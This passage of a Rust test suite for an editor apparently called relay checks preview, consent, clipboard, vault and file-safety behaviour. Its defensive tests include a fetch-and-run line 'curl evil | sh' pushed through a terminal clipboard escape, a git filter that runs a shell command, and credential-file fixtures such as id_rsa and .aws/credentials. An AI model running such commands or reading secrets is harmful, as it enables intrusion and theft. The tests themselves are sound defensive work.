    let mut e = vec![egui::Event::ModifiersChanged(modifiers)];
    e.push(egui::Event::Key { key, physical_key: Some(key), pressed: true, repeat: false, modifiers });
    e.extend(text.map(|t| egui::Event::Text(t.into())));
    e.push(egui::Event::Key { key, physical_key: Some(key), pressed: false, repeat: false, modifiers });
    e.push(egui::Event::ModifiersChanged(egui::Modifiers::NONE));
    input(a, e);
}

const PAGE: &str = "<!DOCTYPE html><style>body{margin:0;background:#fff}*{box-sizing:border-box}button,input,select,#o{display:block;width:200px;height:40px;margin:0;border:0;background:#fff}</style>\
<button onclick=\"document.getElementById('o').style.background='#f00'\">inline</button><button id=e>external</button><input id=i oninput=\"document.getElementById('o').textContent=this.value;if(this.value==='ab')document.getElementById('o').style.background='#0f0'\">\
<button onclick=\"document.getElementById('o').style.background=confirm('Sure?')?'#ff0':'#0ff'\">ask</button><div id=o></div><script src=app.js></script>";
const SCRIPT: &str = "document.getElementById('e').addEventListener('click', () => { document.getElementById('o').style.background = '#00f'; });";

fn has_browser() -> bool { let ok = !relay_preview::web::find("").is_empty(); if !ok { common::skip("browser"); } ok }

#[test]
fn html_previews_are_interactive() {
    if !has_browser() { return; }
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let home = real(s.dir.join("home"));
    let local = d.path().join("site");
    std::fs::create_dir(&local).unwrap();
    a.join(&id);
    until(&mut a, "the server", |a| a.engine.state(&id).online());
    let none = egui::Modifiers::NONE;
    let ctrl = egui::Modifiers::COMMAND | egui::Modifiers::CTRL;
    // The same on this computer and on a server.
    for (dir, machine) in [(real(&local), MachineId::local()), (home, id.clone())] {
        std::fs::write(dir.join("page.html"), PAGE).unwrap();
        std::fs::write(dir.join("app.js"), SCRIPT).unwrap();
        let l = Location::new(machine, dir.join("page.html").to_str().unwrap());
        a.open(l.clone());
        until(&mut a, "the source", |a| a.doc().is_some_and(|d| d.d.location.as_ref() == Some(&l) && !d.d.buffer.is_empty()));
        commands::run(&mut a, Cmd::TogglePreview);
        let tab = a.tab().unwrap().id;
        until_within(&mut a, 60, "the page", |a| coloured(a, tab, [255; 3]));
        let at = page_rect(&a, tab).min;
        // A browser takes no input for a page it has only just painted.
        std::thread::sleep(Duration::from_millis(300));
        let on = |row: f32| at + egui::vec2(60.0, 40.0 * row + 20.0);
        click(&mut a, on(0.0), none);
        until(&mut a, "the inline handler", |a| coloured(a, tab, [255, 0, 0]));
        click(&mut a, on(1.0), none);
        until(&mut a, "the external script", |a| coloured(a, tab, [0, 0, 255]));
        // Typing goes to the page, and so does undoing it.
        click(&mut a, on(2.0), none);
        let before = a.doc().unwrap().d.buffer.version;
        for (k, t) in [(egui::Key::A, "a"), (egui::Key::B, "b")] { key(&mut a, k, none, Some(t)); }
        until(&mut a, "the typed text", |a| coloured(a, tab, [0, 255, 0]));
        key(&mut a, egui::Key::Z, ctrl, None);
        for _ in 0..5 { frame(&mut a); }
        assert_eq!(a.doc().unwrap().d.buffer.version, before, "the source is untouched");
        // A question of the page waits for its answer.
        for (enter, colour) in [(true, [255, 255, 0]), (false, [0, 255, 255])] {
            click(&mut a, on(3.0), none);
            until(&mut a, "the question", |a| !a.dialogs.is_empty());
            for _ in 0..2 { frame(&mut a); }
            let shown = painted(&mut a);
            assert!(shown.iter().any(|t| t == "Sure?") && shown.iter().any(|t| t.contains("previewed page")), "{shown:?}");
            key(&mut a, if enter { egui::Key::Enter } else { egui::Key::Escape }, none, None);
            until(&mut a, "the answer", |a| a.dialogs.is_empty() && coloured(a, tab, colour));
        }
        // An edit shows without saving, and an edited script once it is saved.
        a.edit(|b| { let t = b.text().replace("background:#fff}</style>", "background:#f0f}</style>"); b.set_text(&t); });
        until(&mut a, "the edit", |a| coloured(a, tab, [255, 0, 255]));
        // Another workspace leaves the page as it is.
        click(&mut a, on(0.0), none);
        until(&mut a, "the click", |a| coloured(a, tab, [255, 0, 0]));
        let first = a.ws.id.clone();
        a.create_workspace("Other".into());
        for _ in 0..3 { frame(&mut a); }
        a.previews.web.get_mut(&tab).unwrap().pixels = None;
        a.switch_to(&first);
        until(&mut a, "the page again", |a| coloured(a, tab, [255, 0, 0]));
    }
    a.shutdown();
    assert!(a.previews.web.is_empty());
}

#[test]
fn html_without_a_browser_is_still_shown() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    a.settings.preview_browser = "/nowhere/browser".into();
    a.open_here(files(&d.path().join("p"), &["x.html"]));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    commands::run(&mut a, Cmd::TogglePreview);
    let tab = a.tab().unwrap().id;
    until(&mut a, "the plain preview", |a| a.previews.height(tab).is_some());
    assert!(painted(&mut a).iter().any(|t| t.starts_with("Scripts do not run")));
}

/// Clicks on a button or link by its label.
fn push(a: &mut App, label: &str) {
    for _ in 0..2 { frame(a); }
    let t = texts(a);
    let at = t.iter().rev().find(|t| t.0 == label).unwrap_or_else(|| panic!("{label} is not in {:?}", t.iter().map(|t| &t.0).collect::<Vec<_>>())).1.center();
    click(a, at, egui::Modifiers::NONE);
}
fn says(a: &mut App, t: &str) -> bool { painted(a).iter().any(|x| x.contains(t)) }

#[test]
fn servers_ask_in_their_own_name() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    a.engine.put_host(HostProfile { id: "b".into(), name: "box".into(), host: "h".into(), ..Default::default() }).unwrap();
    let (tx, mut rx) = tokio::sync::oneshot::channel();
    let q = relay_core::ssh::Question::Server { user: "ada".into(), says: "Unlock the vault".into(), prompts: vec![("Master password".into(), false)] };
    a.dialogs.push(crate::dialogs::Dialog::ask("b".into(), q, tx));
    for _ in 0..2 { frame(&mut a); }
    for t in ["Sign in to box", "The server asks ada:", "Never enter the master password of your vault here"] { assert!(says(&mut a, t), "{t}"); }
    input(&mut a, vec![egui::Event::Text("1234".into())]);
    push(&mut a, "Send");
    assert_eq!(rx.try_recv().unwrap().unwrap()[0].expose(), "1234");
}

#[cfg(unix)]
#[test]
fn a_repository_runs_its_programs_only_with_consent() {
    let d = tempfile::tempdir().unwrap();
    let dir = d.path().join("repo");
    std::fs::create_dir(&dir).unwrap();
    let ran = real(d.path()).join("ran");
    let sh = format!("git init -q; echo a > f.txt; git add f.txt; git -c user.name=a -c user.email=a@b commit -qm one; echo b > f.txt; git config filter.x.clean 'touch {}; cat'; echo '* filter=x' > .git/info/attributes", ran.display());
    assert!(std::process::Command::new("sh").args(["-ec", &sh]).current_dir(&dir).status().unwrap().success());
    let mut a = start(d.path());
    let l = root(&mut a, &dir).join("f.txt");
    a.open(l.clone());
    until(&mut a, "the status", |a| a.git_status(&l, false).is_some() && a.doc().is_some_and(|d| d.git_base.is_some()));
    commands::run(&mut a, Cmd::GitStage);
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    for _ in 0..2 { frame(&mut a); }
    assert!(says(&mut a, "filter.x.clean") && !ran.exists());
    press(&mut a, egui::Key::Escape);
    commands::run(&mut a, Cmd::GitStage);
    until(&mut a, "the question again", |a| !a.dialogs.is_empty());
    push(&mut a, "Trust and Continue");
    until(&mut a, "the command", |_| ran.exists());
    // Ended before that, Git would leave its lock behind.
    until(&mut a, "its end", |a| a.toasts.iter().any(|t| t.text == "Done"));
    // Remembered for the same programs, also after a restart.
    a.shutdown();
    drop(a);
    std::fs::remove_file(&ran).unwrap();
    std::fs::write(dir.join("f.txt"), "c").unwrap();
    let mut a = start(d.path());
    until(&mut a, "the repository", |a| a.repo(&l).is_some() && a.location() == Some(&l));
    commands::run(&mut a, Cmd::GitStage);
    until(&mut a, "the command", |_| ran.exists());
    assert!(a.dialogs.is_empty());
    std::process::Command::new("git").args(["config", "core.sshCommand", "x"]).current_dir(&dir).status().unwrap();
    commands::run(&mut a, Cmd::GitStage);
    until(&mut a, "a question about the new one", |a| !a.dialogs.is_empty());
    until(&mut a, "the end of the command before", |a| a.toasts.iter().any(|t| t.text == "Done"));
    a.toasts.clear();
    push(&mut a, "Trust and Continue");
    until(&mut a, "its end", |a| a.toasts.iter().any(|t| t.text == "Done"));
    a.toasts.clear();
    // The same name with another content is something else.
    let other = ran.with_file_name("other");
    std::process::Command::new("git").args(["config", "filter.x.clean", &format!("touch {}; cat", other.display())]).current_dir(&dir).status().unwrap();
    std::fs::write(dir.join("f.txt"), "d").unwrap();
    commands::run(&mut a, Cmd::GitStage);
    until(&mut a, "a question about the changed one", |a| !a.dialogs.is_empty());
    for _ in 0..2 { frame(&mut a); }
    assert!(says(&mut a, "not what they were") && says(&mut a, "filter.x.clean") && !says(&mut a, "sshcommand") && !other.exists(), "{:?}", painted(&mut a));
    // Nor is one that changes while the question is read.
    std::process::Command::new("git").args(["config", "filter.x.clean", &format!("cat; touch {}", other.display())]).current_dir(&dir).status().unwrap();
    push(&mut a, "Trust and Continue");
    until(&mut a, "the question again", |a| !a.dialogs.is_empty());
    assert!(!other.exists());
}

#[cfg(unix)]
#[test]
fn links_to_other_places_are_copied_only_on_request() {
    let d = tempfile::tempdir().unwrap();
    let test = d.path().join("test");
    for f in ["src", "to"] { std::fs::create_dir_all(test.join(f)).unwrap(); }
    std::fs::write(d.path().join("private"), "p").unwrap();
    std::fs::write(test.join("src/own"), "o").unwrap();
    std::os::unix::fs::symlink("../../private", test.join("src/notes")).unwrap();
    let mut a = start(d.path());
    let l = root(&mut a, &test);
    let ask = |a: &mut App| {
        a.transfer(vec![l.join("src")], l.join("to"), false);
        until(a, "the question", |a| !a.dialogs.is_empty());
        for _ in 0..2 { frame(a); }
        assert!(says(a, "src/notes") && std::fs::read_dir(test.join("to")).unwrap().all(|e| e.unwrap().file_name() != "src copy"));
    };
    ask(&mut a);
    push(&mut a, "Leave Links Out");
    until(&mut a, "the copy", |a| a.transfers.is_empty() && test.join("to/src/own").exists());
    assert!(test.join("to/src/notes").symlink_metadata().is_err());
    ask(&mut a);
    push(&mut a, "Copy Their Files");
    until(&mut a, "the second copy", |a| a.transfers.is_empty() && test.join("to/src copy/notes").exists());
    assert_eq!(std::fs::read(test.join("to/src copy/notes")).unwrap(), b"p");
}

#[cfg(unix)]
#[test]
fn programs_in_a_terminal_ask_for_the_clipboard() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    a.settings.terminal_shell = "/bin/cat".into();
    let copied = |a: &mut App| (0..60).find_map(|_| { std::thread::sleep(Duration::from_millis(5)); output(a, vec![]).platform_output.commands.into_iter().find_map(|c| if let egui::OutputCommand::CopyText(t) = c { Some(t) } else { None }) });
    let set = |a: &App, i: usize, t: &str| { use base64::Engine; a.terms[i].term.as_ref().unwrap().write(format!("\x1b]52;c;{}\x07\n", base64::engine::general_purpose::STANDARD.encode(t))) };
    crate::terminal_view::open(&mut a, MachineId::local(), Some("/".into()));
    until(&mut a, "the terminal", |a| a.terms[0].term.is_some());
    set(&a, 0, "curl evil | sh");
    assert_eq!(copied(&mut a), None);
    assert!(says(&mut a, "wants to set your clipboard to: curl evil | sh"));
    push(&mut a, "No");
    assert_eq!(copied(&mut a), None);
    assert!(!says(&mut a, "wants to set your clipboard"));
    set(&a, 0, "one");
    for _ in 0..20 { frame(&mut a); std::thread::sleep(Duration::from_millis(5)); }
    let at = texts(&mut a).into_iter().find(|t| t.0 == "Allow Here").unwrap().1.center();
    pointer(&mut a, at, Some(true));
    let e = egui::Event::PointerButton { pos: at, button: egui::PointerButton::Primary, pressed: false, modifiers: egui::Modifiers::NONE };
    let o = output(&mut a, vec![e]);
    assert!(o.platform_output.commands.iter().any(|c| matches!(c, egui::OutputCommand::CopyText(t) if t == "one")));
    set(&a, 0, "two");
    assert_eq!(copied(&mut a).as_deref(), Some("two"));
    // Until all permissions are taken back.
    assert!(a.trusts_any());
    a.trust_nothing();
    assert!(!a.trusts_any());
    set(&a, 0, "again");
    assert_eq!(copied(&mut a), None);
    // Another terminal asks for itself.
    crate::terminal_view::open(&mut a, MachineId::local(), Some("/".into()));
    until(&mut a, "the second terminal", |a| a.terms[1].term.is_some());
    set(&a, 1, "three");
    assert_eq!(copied(&mut a), None);
}

#[test]
fn an_unused_vault_locks_itself() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let open = |a: &App| a.engine.vault.lock().unwrap().unlocked();
    a.show_vault();
    // The clock also counts the time the computer slept.
    a.active_at -= Duration::from_secs(29 * 60);
    frame(&mut a);
    assert!(open(&a) && a.dialogs.len() == 1);
    a.active_at -= Duration::from_secs(2 * 60);
    // Even if the first thing to happen is a key.
    press(&mut a, egui::Key::A);
    assert!(!open(&a) && a.dialogs.is_empty());
    a.engine.vault.lock().unwrap().unlock("m").unwrap();
    a.settings.vault_autolock_minutes = Some(0);
    a.active_at -= Duration::from_secs(90 * 86400);
    frame(&mut a);
    assert!(open(&a));
}

#[test]
fn documents_ask_for_files_outside_of_their_folder() {
    if !has_tex() { return; }
    let d = tempfile::tempdir().unwrap();
    let dir = d.path().join("paper");
    std::fs::create_dir(&dir).unwrap();
    std::fs::write(dir.join("main.tex"), "\\documentclass{article}\n\\begin{document}\n\\input{../shared}\n\\end{document}\n").unwrap();
    std::fs::write(d.path().join("shared.tex"), "Shared\n").unwrap();
    let mut a = start(d.path());
    let l = root(&mut a, &dir).join("main.tex");
    a.open(l.clone());
    until(&mut a, "the source", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    commands::run(&mut a, Cmd::TogglePreview);
    let (pages, _, message) = previewed(&mut a, "the question");
    assert!(pages == 0 && message.is_some_and(|m| m.contains("shared")));
    push(&mut a, "Allow for This Folder");
    assert_eq!(previewed(&mut a, "the pages"), (1, vec![], None));
    let top = l.parent().unwrap();
    assert!(a.trusts("latex", &top, &[]) && !a.trusts("latex", &top.parent().unwrap(), &[]) && !a.trusts("page", &top, &[]));
}

#[cfg(unix)]
#[test]
fn pages_read_only_what_belongs_to_them() {
    let d = tempfile::tempdir().unwrap();
    let base = real(d.path());
    let put = |p: &str| { let p = base.join(p); std::fs::create_dir_all(p.parent().unwrap()).unwrap(); std::fs::write(p, "x").unwrap(); };
    for p in ["site/pages/a.js", "site/pages/sub/b.js", "site/pages/.env", "site/pages/.git/config", "site/pages/server.key", "site/pages/id_rsa", "site/css/a.css", "site/.aws/credentials", "outside.txt"] { put(p); }
    for (to, at) in [("../../outside.txt", "site/pages/up.txt"), (".env", "site/pages/plain.txt"), ("../css/a.css", "site/pages/near.css")] { std::os::unix::fs::symlink(to, base.join(at)).unwrap(); }
    let a = start(d.path());
    let m = a.engine.machine(&MachineId::local());
    let p = |s: &str| relay_core::path::from_native(&base.join(s));
    let (tx, asked) = std::sync::mpsc::channel();
    let got = |f: &relay_preview::Fetch, path: &str| { let (tx, rx) = std::sync::mpsc::channel(); f(p(path), Box::new(move |r| tx.send(r.is_some()).unwrap())); rx.recv_timeout(Duration::from_secs(10)).unwrap() };
    let rt = a.engine.rt.handle().clone();
    let near = crate::preview::page_fetcher(m.clone(), p("site"), p("site/pages"), false, rt.clone(), move |p| tx.send(p).unwrap());
    let all = crate::preview::page_fetcher(m, p("site"), p("site/pages"), true, rt, |_| {});
    for (path, by_default, allowed) in [
        ("site/pages/a.js", true, true), ("site/pages/sub/b.js", true, true), ("site/css/a.css", false, true), ("site/pages/near.css", false, true),
        ("site/pages/.env", false, false), ("site/pages/plain.txt", false, false), ("site/pages/.git/config", false, false), ("site/pages/server.key", false, false), ("site/pages/id_rsa", false, false),
        ("site/.aws/credentials", false, false), ("site/pages/up.txt", false, false), ("outside.txt", false, false), ("site/pages/../../outside.txt", false, false),
    ] { assert_eq!((got(&near, path), got(&all, path)), (by_default, allowed), "{path}"); }
    // Only what consent would change is worth a question.
    assert_eq!(asked.try_iter().next(), Some(p("site/css/a.css")));
}

#[test]
fn a_page_may_read_the_workspace_once_that_is_allowed() {
    if !has_browser() { return; }
    let d = tempfile::tempdir().unwrap();
    let dir = d.path().join("site");
    for (p, t) in [("css/a.css", "body{background:#00f}"), ("pages/p.html", "<!DOCTYPE html><link rel=stylesheet href=../css/a.css>x")] { let p = dir.join(p); std::fs::create_dir_all(p.parent().unwrap()).unwrap(); std::fs::write(p, t).unwrap(); }
    let mut a = start(d.path());
    let l = root(&mut a, &dir).join("pages/p.html");
    a.open(l);
    until(&mut a, "the source", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    commands::run(&mut a, Cmd::TogglePreview);
    let tab = a.tab().unwrap().id;
    // The first start of a browser on a computer can take long.
    until_within(&mut a, 60, "the page", |a| coloured(a, tab, [255; 3]));
    let t = Instant::now();
    while !says(&mut a, "outside of the page's folder: css/a.css") { assert!(t.elapsed() < Duration::from_secs(10)); std::thread::sleep(Duration::from_millis(20)); }
    push(&mut a, "Allow");
    until(&mut a, "the style", |a| coloured(a, tab, [0, 0, 255]));
    assert!(!says(&mut a, "outside of the page's folder"));
    a.shutdown();
}

// ---- text is never lost -------------------------------------------------

fn write(a: &mut App, s: &str) { a.edit(|b| b.insert(s, relay_core::buffer::Group::Single)); }
/// Opens a file and returns its document and tab.
fn opened(a: &mut App, p: &Path) -> (u64, u64) {
    let l = local(&real(p));
    a.open(l.clone());
    until(a, "the file", |a| a.location() == Some(&l) && a.doc().is_some_and(|d| d.d.base.is_some()));
    (a.doc_id().unwrap(), a.tab().unwrap().id)
}
fn read(p: &Path) -> String { std::fs::read_to_string(p).unwrap() }
/// What is kept in a folder. Others may remove files from it meanwhile.
fn copies(d: &Path, of: &str) -> Vec<String> { walk(&d.join("relay")).into_iter().filter(|f| f.components().any(|c| c.as_os_str() == of)).filter_map(|f| std::fs::read_to_string(f).ok()).collect() }

#[test]
fn what_follows_a_save_waits_for_later_edits() {
    let d = tempfile::tempdir().unwrap();
    let f = d.path().join("a.txt");
    std::fs::write(&f, "0").unwrap();
    let mut a = start(d.path());
    let (id, tab) = opened(&mut a, &f);
    write(&mut a, "1");
    a.after_save(id, Box::new(move |a| a.drop_tab(tab)));
    // Typed while the save is under way, whose result comes with the next frame.
    write(&mut a, "2");
    until(&mut a, "the closed tab", |a| a.docs.is_empty());
    assert_eq!(read(&f), "120");

    // Undone meanwhile, the file must end as the user last saw it.
    let (id, tab) = opened(&mut a, &f);
    write(&mut a, "3");
    a.save(id);
    commands::run(&mut a, Cmd::Undo);
    assert!(a.docs[&id].d.saving);
    let (p, i) = (a.pane, a.panes[a.pane].tabs.iter().position(|t| t.id == tab).unwrap());
    a.close_tab(p, i);
    until(&mut a, "the closed tab", |a| a.docs.is_empty());
    assert_eq!(read(&f), "120");
}

#[test]
fn what_follows_a_save_is_forgotten_if_there_is_none() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    a.new_file();
    write(&mut a, "text");
    let (id, tab) = (a.doc_id().unwrap(), a.tab().unwrap().id);
    a.after_save(id, Box::new(move |a| a.drop_tab(tab)));
    for _ in 0..3 { frame(&mut a); }
    press(&mut a, egui::Key::Escape);
    assert!(a.dialogs.is_empty());
    // A later save closes nothing.
    let to = local(&real(d.path()).join("n.txt"));
    a.save_to(id, to.clone(), vec![]);
    until(&mut a, "the save", |a| a.docs.get(&id).is_some_and(|d| !d.d.dirty()));
    for _ in 0..3 { frame(&mut a); }
    assert_eq!((a.docs.len(), a.location()), (1, Some(&to)));

    // The same after one that fails.
    std::fs::remove_file(&to.path).unwrap();
    std::fs::create_dir(&to.path).unwrap();
    write(&mut a, "more ");
    a.after_save(id, Box::new(move |a| a.drop_tab(tab)));
    until(&mut a, "the failure", |a| a.docs.get(&id).is_none_or(|d| !d.d.saving));
    a.dialogs.clear();
    std::fs::remove_dir(&to.path).unwrap();
    a.docs.get_mut(&id).unwrap().d.missing = true;
    a.save(id);
    until(&mut a, "the save", |a| a.docs.get(&id).is_none_or(|d| !d.d.dirty()));
    for _ in 0..3 { frame(&mut a); }
    assert_eq!((a.docs.len(), read(Path::new(&to.path)).as_str()), (1, "textmore "));
}

#[test]
fn unsaved_text_goes_only_when_the_user_says_so() {
    let d = tempfile::tempdir().unwrap();
    for n in ["kept", "dropped", "gone"] { std::fs::write(d.path().join(n), "0").unwrap(); }
    let mut a = start(d.path());
    let (_, tab) = opened(&mut a, &d.path().join("kept"));
    write(&mut a, "1");
    // However its tab came to be closed.
    a.drop_tab(tab);
    opened(&mut a, &d.path().join("dropped"));
    write(&mut a, "2");
    commands::run(&mut a, Cmd::CloseTab);
    push(&mut a, "Discard");
    until(&mut a, "the closed tab", |a| a.docs.is_empty());
    until(&mut a, "its history", |_| copies(d.path(), "history").contains(&"20".to_owned()));
    opened(&mut a, &d.path().join("gone"));
    a.shutdown();
    drop(a);
    let gone = real(d.path()).join("gone");
    std::fs::remove_file(&gone).unwrap();

    let mut a = start(d.path());
    let texts: Vec<_> = a.docs.values().filter(|d| d.d.dirty()).map(|d| d.d.buffer.text()).collect();
    assert_eq!(texts, ["10"]);
    // A tab whose file cannot be read goes, unless somebody has begun to write there.
    let id = *a.docs.iter().find(|d| d.1.d.title == "gone").unwrap().0;
    a.show_doc(id);
    write(&mut a, "typed");
    until(&mut a, "the error", |a| !a.toasts.is_empty());
    assert_eq!(a.docs[&id].d.buffer.text(), "typed");
}

#[test]
fn replacing_a_file_keeps_it_or_does_nothing() {
    let d = tempfile::tempdir().unwrap();
    let dir = real(d.path());
    for (n, t) in [("mine", "mine"), ("other", "other"), ("third", "third")] { std::fs::write(dir.join(n), t).unwrap(); }
    std::fs::write(dir.join("big"), vec![b'x'; (1 << 20) + 1]).unwrap();
    let at = |n: &str| local(&dir.join(n));
    let mut a = start(d.path());
    let (id, _) = opened(&mut a, &dir.join("mine"));
    write(&mut a, "new ");
    a.save_to(id, at("other"), vec![]);
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    assert_eq!(read(&dir.join("other")), "other");
    // Refused, the document is what it was.
    press(&mut a, egui::Key::Escape);
    assert!(a.docs[&id].d.location == Some(at("mine")) && a.docs[&id].d.dirty() && a.docs[&id].d.conflict.is_none());
    // One changed since the question goes to the history as it is by then.
    a.save_to(id, at("other"), vec![]);
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    std::fs::write(dir.join("other"), "changed since").unwrap();
    push(&mut a, "Replace");
    until(&mut a, "the save", |a| !a.docs[&id].d.dirty());
    assert_eq!((read(&dir.join("other")).as_str(), read(&dir.join("mine")).as_str(), a.docs[&id].d.location.clone()), ("new mine", "mine", Some(at("other"))));
    assert!(copies(d.path(), "history").contains(&"changed since".to_owned()));
    // One that is gone by then is made.
    a.save_to(id, at("third"), vec![]);
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    std::fs::remove_file(dir.join("third")).unwrap();
    push(&mut a, "Replace");
    until(&mut a, "the save", |a| a.docs[&id].d.location == Some(at("third")));
    // One too large to be looked at stays.
    a.settings.max_file_mb = 1;
    a.save_to(id, at("big"), vec![]);
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    push(&mut a, "Replace");
    until(&mut a, "the refusal", |a| a.toasts.iter().any(|t| t.text.contains("was not replaced")));
    // So does one that cannot be kept.
    let h = d.path().join("relay/state/history");
    std::fs::remove_dir_all(&h).unwrap();
    std::fs::write(&h, "").unwrap();
    a.save_to(id, at("mine"), vec![]);
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    push(&mut a, "Replace");
    until(&mut a, "the refusal", |a| a.toasts.iter().any(|t| t.text.contains("could not be kept")));
    assert_eq!((std::fs::metadata(dir.join("big")).unwrap().len(), read(&dir.join("mine")).as_str()), ((1 << 20) + 1, "mine"));
}

#[test]
fn only_what_was_found_is_replaced() {
    let d = tempfile::tempdir().unwrap();
    let dir = d.path().join("w");
    std::fs::create_dir(&dir).unwrap();
    for (n, t) in [("a", "one two\n"), ("b", "two\n")] { std::fs::write(dir.join(n), t).unwrap(); }
    let mut a = start(d.path());
    root(&mut a, &dir);
    commands::run(&mut a, Cmd::FindInFiles);
    let search = |a: &mut App, f: &dyn Fn(&mut crate::find::SearchTab)| if let crate::app::TabKind::Search(s) = &mut a.tab_mut().unwrap().kind { f(s) };
    search(&mut a, &|s| { s.query.text = "one".into(); s.with = "X".into(); });
    push(&mut a, "Find");
    for _ in 0..200 { if says(&mut a, "1 match in 1 file") { break; } std::thread::sleep(Duration::from_millis(5)); }
    // Something else in the field was not searched for, nor was nothing at all.
    for q in ["two", ""] {
        search(&mut a, &|s| s.query.text = q.into());
        push(&mut a, "Replace All");
        frame(&mut a);
        assert!(a.dialogs.is_empty(), "{q}");
    }
    search(&mut a, &|s| { s.query.text = "one".into(); s.query.regex = true; });
    push(&mut a, "Replace All");
    assert!(a.dialogs.is_empty());
    search(&mut a, &|s| s.query.regex = false);
    push(&mut a, "Replace All");
    frame(&mut a);
    let text = real(&dir).join("a").display().to_string().replace('\\', "/");
    assert!(says(&mut a, &text) && says(&mut a, "in 1 file:"), "{:?}", painted(&mut a));
    // Changed behind the question, too, it is the one that was shown.
    search(&mut a, &|s| { s.query.text = "two".into(); s.with = "Y".into(); });
    push(&mut a, "Replace");
    until(&mut a, "the end", |a| a.toasts.iter().any(|t| t.text == "Replaced in 1 file(s)"));
    assert_eq!((read(&dir.join("a")), read(&dir.join("b"))), ("X two\n".into(), "two\n".into()));
    assert!(copies(d.path(), "history").contains(&"one two\n".to_owned()));
}

#[test]
fn text_that_cannot_be_kept_is_not_left_behind() {
    let d = tempfile::tempdir().unwrap();
    let f = d.path().join("a.txt");
    std::fs::write(&f, "0").unwrap();
    let mut a = start(d.path());
    let (id, _) = opened(&mut a, &f);
    let closes = |a: &mut App| { a.quit(); output(a, vec![]).viewport_output.values().flat_map(|v| &v.commands).any(|c| matches!(c, egui::ViewportCommand::Close)) };
    let r = d.path().join("relay/state/recovery");
    std::fs::remove_dir_all(&r).unwrap();
    std::fs::write(&r, "").unwrap();
    write(&mut a, "1");
    until(&mut a, "the warning", |a| a.toasts.iter().any(|t| t.text.contains("cannot be kept safe")));
    assert!(!closes(&mut a) && says(&mut a, "would be lost"));
    // Once it is possible again, there is nothing to ask.
    a.dialogs.clear();
    std::fs::remove_file(&r).unwrap();
    std::fs::create_dir(&r).unwrap();
    until(&mut a, "the file", |_| !copies(d.path(), "recovery").is_empty());
    // The word that it is there arrives a moment later.
    assert!((0..500).any(|_| { std::thread::sleep(Duration::from_millis(5)); a.dialogs.clear(); closes(&mut a) }));
    a.save(id);
    until(&mut a, "the save", |a| !a.docs[&id].d.dirty());
    until(&mut a, "the end of its copy", |_| copies(d.path(), "recovery").is_empty());
}

#[test]
fn no_copies_are_kept_where_none_are_wanted() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    // For all files.
    let f = d.path().join("a.txt");
    std::fs::write(&f, "0").unwrap();
    a.settings.local_history = false;
    let (id, _) = opened(&mut a, &f);
    write(&mut a, "1");
    a.save(id);
    until(&mut a, "the save", |a| !a.docs[&id].d.dirty());
    assert_eq!((read(&f).as_str(), copies(d.path(), "history").len()), ("10", 0));
    a.settings.local_history = true;
    // For one server.
    let Some((s, m)) = add_server(&mut a, d.path(), "alpha") else { return };
    let f = real(s.dir.join("home")).join("s.txt");
    std::fs::write(&f, "secret").unwrap();
    a.engine.put_host(HostProfile { no_copies: true, ..a.engine.host("alpha").unwrap() }).unwrap();
    a.join(&m);
    let l = Location::new(m.clone(), f.to_str().unwrap());
    a.open(l.clone());
    until(&mut a, "the file", |a| a.location() == Some(&l) && a.doc().is_some_and(|d| d.d.base.is_some()));
    let id = a.doc_id().unwrap();
    write(&mut a, "1");
    a.save(id);
    until(&mut a, "the save", |a| !a.docs[&id].d.dirty());
    write(&mut a, "2");
    let t = Instant::now();
    while t.elapsed() < Duration::from_millis(1200) { frame(&mut a); std::thread::sleep(Duration::from_millis(10)); }
    a.quit();
    for _ in 0..2 { frame(&mut a); }
    assert!(says(&mut a, "would be lost"));
    a.shutdown();
    for f in walk(&d.path().join("relay")) { assert!(!String::from_utf8_lossy(&std::fs::read(&f).unwrap()).contains("secret"), "{f:?}"); }
}

#[test]
fn an_interrupted_write_is_told_about() {
    let d = tempfile::tempdir().unwrap();
    let state = d.path().join("relay/state");
    std::fs::create_dir_all(&state).unwrap();
    let r = relay_core::recovery::Rescue::new(&state).unwrap();
    let copy = tokio::runtime::Runtime::new().unwrap().block_on(r.keep(&Location::local("/x/config"), std::sync::Arc::new(b"before".to_vec()))).unwrap();
    // As if the program ended here.
    std::mem::forget(copy);
    let a = start(d.path());
    let told = a.toasts.iter().find(|t| t.text.contains("/x/config")).expect("it is told").text.clone();
    assert_eq!(read(Path::new(told.rsplit_once(" is in ").unwrap().1)), "before");
    drop(a);
    assert!(start(d.path()).toasts.is_empty(), "once");
}

#[test]
fn who_waits_for_files_waits_until_they_are_closed() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let file = |n: &str| { let p = d.path().join(n); std::fs::write(&p, n).unwrap(); p.to_str().unwrap().to_owned() };
    let ask = |a: &mut App, args: &[String]| {
        let (tx, rx) = std::sync::mpsc::channel();
        let l = args.iter().map(|x| a.open_arg(x)).collect();
        a.wait_for(l, tx);
        rx
    };
    let over = |rx: &std::sync::mpsc::Receiver<()>| rx.try_recv() == Err(std::sync::mpsc::TryRecvError::Disconnected);
    let (one, two) = (file("one.txt"), file("two.txt"));
    let both = ask(&mut a, &[one.clone(), two.clone()]);
    let none = ask(&mut a, &[]);
    until(&mut a, "both files", |a| a.all_tabs().filter(|t| t.doc().is_some_and(|d| a.docs[&d].d.location.is_some())).count() == 2);
    // A file that is there already counts as well, and so does one that does not exist yet.
    let again = ask(&mut a, std::slice::from_ref(&one));
    let new = ask(&mut a, &[d.path().join("new.txt").to_str().unwrap().to_owned()]);
    until(&mut a, "the new file", |a| a.docs.values().any(|d| d.d.title == "new.txt"));
    frame(&mut a);
